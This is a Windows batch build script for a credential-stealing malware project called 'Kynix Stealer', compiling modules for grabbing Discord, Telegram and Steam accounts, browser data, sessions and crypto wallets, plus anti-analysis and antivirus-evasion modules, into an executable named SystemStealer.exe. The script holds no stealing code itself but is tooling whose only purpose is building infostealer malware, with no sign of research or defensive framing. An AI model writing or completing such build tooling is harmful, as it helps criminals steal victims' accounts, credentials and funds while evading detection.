@echo off
setlocal enabledelayedexpansion

echo ======================================================
echo           KYNIX STEALER - BUILD SYSTEM
echo ======================================================

REM Check for config.h
if not exist config.h (
    echo [!] ERROR: config.h not found!
    exit /b 1
)

REM Cleanup old build artifacts
if exist SystemStealer.exe del SystemStealer.exe /q /f
if exist *.o del *.o /q /f

echo [*] Compiling 15 modules...
echo [*] This profile: Premier Edition (No Obfuscation)

g++ -std=c++17 -O2 -DWIN32_LEAN_AND_MEAN -D_CRT_SECURE_NO_WARNINGS ^
    main.cpp ^
    sysinfo.cpp ^
    discord.cpp ^
    utils.cpp ^
    browser_data.cpp ^
    file_grabber.cpp ^
    discord_stealer.cpp ^
    mcclient.cpp ^
    telegram_stealer.cpp ^
    steam_stealer.cpp ^
    steam_dumper.cpp ^
    session_stealer.cpp ^
    crypto_scanner.cpp ^
    anti_analysis.cpp ^
    defender_utils.cpp ^
    -o SystemStealer.exe ^
    -static -lws2_32 -liphlpapi -lnetapi32 -ladvapi32 -lshell32 -luser32 -lkernel32 ^
    -lwinhttp -lgdiplus -lgdi32 -lole32 -lshlwapi -luuid -lcrypt32 -lbcrypt

if %ERRORLEVEL% NEQ 0 (
    echo.
    echo [!] FATAL ERROR: Compilation failed!
    exit /b %ERRORLEVEL%
)

echo.
echo [✓] Build Successful: SystemStealer.exe
echo [✓] Modules Integrated: 14/14
echo ======================================================
exit /b 0